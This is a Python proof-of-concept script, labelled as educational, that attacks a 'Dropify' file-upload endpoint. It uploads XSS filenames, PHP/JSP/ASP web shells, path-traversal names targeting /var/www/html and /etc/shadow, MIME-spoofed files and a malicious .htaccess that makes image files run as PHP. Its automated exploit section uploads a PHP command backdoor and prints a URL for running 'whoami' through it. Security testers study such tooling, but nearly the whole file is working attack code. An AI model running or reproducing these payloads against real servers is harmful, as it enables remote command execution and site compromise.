#!/usr/bin/env python3
"""
Dropify Security Vulnerability PoC
Demonstrates: XSS, Client-Side Bypass, Path Traversal, Malicious File Upload
For educational/security testing purposes ONLY
"""

import requests
import os
import sys
import json
from urllib.parse import urljoin
from bs4 import BeautifulSoup
import time
import base64

class DropifyVulnerabilityTester:
    def __init__(self, base_url, target_file_input=None):
        self.base_url = base_url.rstrip('/')
        self.session = requests.Session()
        self.target_file_input = target_file_input or 'file'
        self.vulnerabilities = []
        self.csrf_token = None
        
    def test_xss_via_filename(self, upload_url):
        """Test XSS vulnerability through filename injection"""
        print(f"\n[+] Testing XSS via malicious filename...")
        
        test_cases = [
            "<script>alert('XSS')</script>.jpg",
            "<img src=x onerror=alert('XSS')>.png",
            "';alert('XSS');//.gif",
            "test.jpg\"><script>alert('XSS')</script>"
        ]
        
        for filename in test_cases:
            files = {
                self.target_file_input: (filename, b"test content", "image/jpeg")
            }
            
            try:
                response = self.session.post(upload_url, files=files)
                
                # Check if filename is reflected without sanitization
                if filename in response.text:
                    print(f"  [✓] XSS vector reflected: {filename[:50]}...")
                    print(f"  [!] Vulnerability found! Filename appears unescaped in response")
                    self.vulnerabilities.append({
                        'type': 'XSS',
                        'vector': filename,
                        'url': upload_url
                    })
                else:
                    print(f"  [✗] Not reflected (or sanitized): {filename[:30]}...")
                    
            except Exception as e:
                print(f"  [!] Error: {e}")
                
    def test_client_side_bypass(self, upload_url):
        """Test bypassing client-side validation with large files"""
        print(f"\n[+] Testing client-side validation bypass...")
        
        # Create large file (10MB)
        large_file_content = b"A" * (10 * 1024 * 1024)
        
        files = {
            self.target_file_input: ("large_file.jpg", large_file_content, "image/jpeg")
        }
        
        try:
            response = self.session.post(upload_url, files=files)
            
            if response.status_code == 200:
                print(f"  [✓] File accepted despite being 10MB")
                print(f"  [!] Validation bypass successful!")
                self.vulnerabilities.append({
                    'type': 'Client-Side Bypass',
                    'details': 'Large file (10MB) accepted despite client-side limits'
                })
            else:
                print(f"  [✗] File rejected: HTTP {response.status_code}")
                
        except Exception as e:
            print(f"  [!] Error: {e}")
    
    def test_malicious_file_types(self, upload_url):
        """Test uploading malicious file types (PHP, executable, etc.)"""
        print(f"\n[+] Testing malicious file type upload...")
        
        malicious_files = [
            ("shell.php", "<?php system($_GET['cmd']); ?>"),
            ("malware.exe", b"MZ" + b"A" * 100),
            ("payload.jsp", "<% Runtime.getRuntime().exec(request.getParameter('cmd')); %>"),
            ("backdoor.asp", "<% eval request(\"cmd\") %>"),
            ("test.phtml", "<?php echo 'vulnerable'; ?>"),
            ("double_extension.jpg.php", "<?php echo 'Backdoor'; ?>"),
            ("image.jpg.png", "<?php echo 'Backdoor'; ?>"),
        ]
        
        for filename, content in malicious_files:
            if isinstance(content, str):
                content = content.encode()
                
            files = {
                self.target_file_input: (filename, content, "application/octet-stream")
            }
            
            try:
                response = self.session.post(upload_url, files=files)
                
                if response.status_code == 200:
                    print(f"  [✓] Uploaded: {filename}")
                    print(f"  [!] Potentially dangerous file accepted!")
                    self.vulnerabilities.append({
                        'type': 'Malicious File Upload',
                        'file': filename,
                        'url': upload_url
                    })
                else:
                    print(f"  [✗] Rejected: {filename} (HTTP {response.status_code})")
                    
            except Exception as e:
                print(f"  [!] Error: {e}")
    
    def test_path_traversal(self, upload_url):
        """Test path traversal in uploads"""
        print(f"\n[+] Testing path traversal attacks...")
        
        traversal_files = [
            ("../../../../var/www/html/shell.php", "<?php echo 'backdoor'; ?>"),
            ("../test/../test.jpg", "test"),
            ("....//....//etc/passwd", "test"),
            ("../../../etc/shadow", "test"),
        ]
        
        for filename, content in traversal_files:
            if isinstance(content, str):
                content = content.encode()
                
            files = {
                self.target_file_input: (filename, content, "image/jpeg")
            }
            
            try:
                response = self.session.post(upload_url, files=files)
                
                if response.status_code == 200:
                    print(f"  [✓] File accepted with path: {filename}")
                    self.vulnerabilities.append({
                        'type': 'Path Traversal',
                        'path': filename,
                        'url': upload_url
                    })
                else:
                    print(f"  [✗] Rejected: {filename}")
                    
            except Exception as e:
                print(f"  [!] Error: {e}")
    
    def test_content_type_spoofing(self, upload_url):
        """Test MIME type spoofing"""
        print(f"\n[+] Testing MIME type spoofing...")
        
        spoof_cases = [
            ("shell.php", "image/jpeg"),
            ("malware.jpg", "image/png"),
            ("backdoor.php", "application/octet-stream"),
        ]
        
        for filename, mime_type in spoof_cases:
            files = {
                self.target_file_input: (filename, b"<?php echo 'test'; ?>", mime_type)
            }
            
            try:
                response = self.session.post(upload_url, files=files)
                
                if response.status_code == 200:
                    print(f"  [✓] Spoof accepted: {filename} as {mime_type}")
                    self.vulnerabilities.append({
                        'type': 'MIME Type Spoofing',
                        'file': filename,
                        'mime': mime_type,
                        'url': upload_url
                    })
                else:
                    print(f"  [✗] Spoof rejected: {filename} as {mime_type}")
                    
            except Exception as e:
                print(f"  [!] Error: {e}")
    
    def test_empty_file(self, upload_url):
        """Test empty file upload"""
        print(f"\n[+] Testing empty file upload...")
        
        files = {
            self.target_file_input: ("empty.jpg", b"", "image/jpeg")
        }
        
        try:
            response = self.session.post(upload_url, files=files)
            
            if response.status_code == 200:
                print(f"  [✓] Empty file accepted")
                print(f"  [!] Potential DoS vector")
                self.vulnerabilities.append({
                    'type': 'Empty File Upload',
                    'details': 'Server accepted empty file'
                })
            else:
                print(f"  [✗] Empty file rejected")
                
        except Exception as e:
            print(f"  [!] Error: {e}")
    
    def test_multipart_form_data_injection(self, upload_url):
        """Test multipart/form-data injection"""
        print(f"\n[+] Testing multipart form data injection...")
        
        injection_cases = [
            'a="b"',
            '";', 'filename="..\\..\\file",',
            'filename="../../../file"'
        ]
        
        for injection in injection_cases:
            files = {
                self.target_file_input: (injection, b"test", "image/jpeg")
            }
            
            try:
                response = self.session.post(upload_url, files=files)
                
                if response.status_code == 200:
                    print(f"  [✓] Injection accepted: {injection[:30]}...")
                    self.vulnerabilities.append({
                        'type': 'Form Data Injection',
                        'payload': injection,
                        'url': upload_url
                    })
                else:
                    print(f"  [✗] Injection rejected: {injection[:30]}...")
                    
            except Exception as e:
                print(f"  [!] Error: {e}")
    
    def test_rapid_file_upload_dos(self, upload_url, num_requests=50):
        """Test DoS via rapid file uploads"""
        print(f"\n[+] Testing rate limiting/DOS potential...")
        
        upload_times = []
        
        for i in range(min(num_requests, 10)):
            start_time = time.time()
            
            files = {
                self.target_file_input: (f"test_{i}.jpg", b"A" * 1024, "image/jpeg")
            }
            
            try:
                response = self.session.post(upload_url, files=files)
                end_time = time.time()
                
                upload_times.append(end_time - start_time)
                
                if response.status_code == 200:
                    print(f"  [{i}] Upload successful ({(end_time-start_time):.2f}s)")
                else:
                    print(f"  [{i}] Upload failed with {response.status_code}")
                    
            except Exception as e:
                print(f"  [{i}] Error: {e}")
                
            time.sleep(0.1)
        
        if len(upload_times) > 1:
            avg_time = sum(upload_times) / len(upload_times)
            print(f"  [!] Average upload time: {avg_time:.2f}s")
            
            if avg_time < 0.5:
                print(f"  [!] Fast upload detected - potential DoS risk")
                self.vulnerabilities.append({
                    'type': 'DoS Potential',
                    'details': 'Rapid uploads accepted without rate limiting'
                })
    
    def extract_csrf_token(self, url):
        """Extract CSRF token from HTML if present"""
        try:
            response = self.session.get(url)
            soup = BeautifulSoup(response.text, 'html.parser')
            
            # Common CSRF token patterns
            csrf_inputs = soup.find_all('input', type='hidden')
            for inp in csrf_inputs:
                if 'csrf' in inp.get('name', '').lower() or '_token' in inp.get('name', '').lower():
                    self.csrf_token = inp.get('value')
                    print(f"[+] Found CSRF token: {self.csrf_token[:20]}...")
                    return self.csrf_token
        except Exception as e:
            print(f"[!] Could not extract CSRF token: {e}")
        return None
    
    def run_all_tests(self, upload_url=None):
        """Run all vulnerability tests"""
        print("="*60)
        print("DROPIFY SECURITY VULNERABILITY TESTER")
        print("="*60)
        
        if not upload_url:
            upload_url = urljoin(self.base_url, "/upload")
            print(f"[*] Using upload endpoint: {upload_url}")
        
        # Extract CSRF token if needed
        self.extract_csrf_token(self.base_url)
        
        # Run all tests
        self.test_xss_via_filename(upload_url)
        self.test_client_side_bypass(upload_url)
        self.test_malicious_file_types(upload_url)
        self.test_path_traversal(upload_url)
        self.test_content_type_spoofing(upload_url)
        self.test_empty_file(upload_url)
        self.test_multipart_form_data_injection(upload_url)
        self.test_rapid_file_upload_dos(upload_url)
        
        # Summary
        self.print_summary()
    
    def print_summary(self):
        """Print vulnerability summary"""
        print("\n" + "="*60)
        print("VULNERABILITY SUMMARY")
        print("="*60)
        
        if not self.vulnerabilities:
            print("[✓] No vulnerabilities detected (or tests failed)")
            return
        
        print(f"[!] Found {len(self.vulnerabilities)} potential vulnerabilities:\n")
        
        vuln_types = {}
        for vuln in self.vulnerabilities:
            vuln_type = vuln.get('type', 'Unknown')
            if vuln_type not in vuln_types:
                vuln_types[vuln_type] = []
            vuln_types[vuln_type].append(vuln)
        
        for vuln_type, vulns in vuln_types.items():
            print(f"  [{vuln_type}]")
            for v in vulns[:3]:  # Show first 3 examples
                details = v.get('details') or v.get('file') or v.get('path') or ''
                print(f"      - {details}")
            if len(vulns) > 3:
                print(f"      ... and {len(vulns) - 3} more")
            print()

# Advanced exploit: Automated Payload Generation
class DropifyExploitGenerator:
    @staticmethod
    def create_xss_payload():
        """Generate XSS payload disguised as image"""
        payloads = []
        
        # Various encoding techniques
        xss_payloads = [
            '<script>alert("XSS");</script>',
            '<img src=x onerror=alert("XSS")>',
            'javascript:alert("XSS")',
            '"><script>alert("XSS")</script>',
            "'><script>alert('XSS')</script>",
            '%3Cscript%3Ealert(%22XSS%22)%3C/script%3E',
        ]
        
        for payload in xss_payloads:
            payloads.append({
                'filename': f"{payload}.jpg",
                'content': b"GIF87a" * 100,  # Valid GIF header
                'type': 'image/gif'
            })
            
        return payloads
    
    @staticmethod
    def create_php_backdoor():
        """Generate PHP web shell"""
        backdoor = """<?php
        if(isset($_GET['cmd'])){
            echo "<pre>";
            system($_GET['cmd']);
            echo "</pre>";
        }
        ?>"""
        
        return {
            'filename': 'backdoor.php',
            'content': backdoor.encode(),
            'type': 'image/jpeg'  # MIME spoofing
        }
    
    @staticmethod
    def create_malicious_htaccess():
        """Generate .htaccess that allows PHP execution in image directories"""
        content = """AddType application/x-httpd-php .jpg
        AddHandler application/x-httpd-php .gif
        AddType application/x-httpd-php .png"""
        
        return {
            'filename': '.htaccess',
            'content': content.encode(),
            'type': 'text/plain'
        }

# Automated exploitation example
def automated_exploit(base_url):
    """
    Automated exploit function
    """
    tester = DropifyVulnerabilityTester(base_url)
    
    # Create payloads
    exploit_gen = DropifyExploitGenerator()
    
    # Test XSS
    print("[*] Trying XSS exploit...")
    xss_payloads = exploit_gen.create_xss_payload()
    for payload in xss_payloads:
        files = {
            'file': (payload['filename'], payload['content'], payload['type'])
        }
        try:
            response = requests.post(urljoin(base_url, '/upload'), files=files)
            if response.status_code == 200:
                print(f"  [✓] XSS payload uploaded: {payload['filename']}")
        except:
            pass
    
    # Test PHP backdoor
    print("[*] Trying PHP backdoor upload...")
    backdoor = exploit_gen.create_php_backdoor()
    files = {
        'file': (backdoor['filename'], backdoor['content'], backdoor['type'])
    }
    try:
        response = requests.post(urljoin(base_url, '/upload'), files=files)
        if response.status_code == 200:
            print(f"  [✓] PHP backdoor uploaded!")
            print(f"  [*] Try accessing: {base_url}/uploads/backdoor.php?cmd=whoami")
    except:
        pass

# ==============================
# MAIN EXECUTION
# ==============================

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python dropify_poc.py <base_url> [upload_endpoint]")
        print("Example: python dropify_poc.py http://localhost:8000 /upload.php")
        sys.exit(1)
    
    base_url = sys.argv[1]
    upload_url = sys.argv[2] if len(sys.argv) > 2 else None
    
    # Create tester and run all tests
    tester = DropifyVulnerabilityTester(base_url)
    tester.run_all_tests(upload_url)
    
    # Example of automated exploit
    print("\n" + "="*60)
    print("AUTOMATED EXPLOIT ATTEMPT")
    print("="*60)
    automated_exploit(base_url)
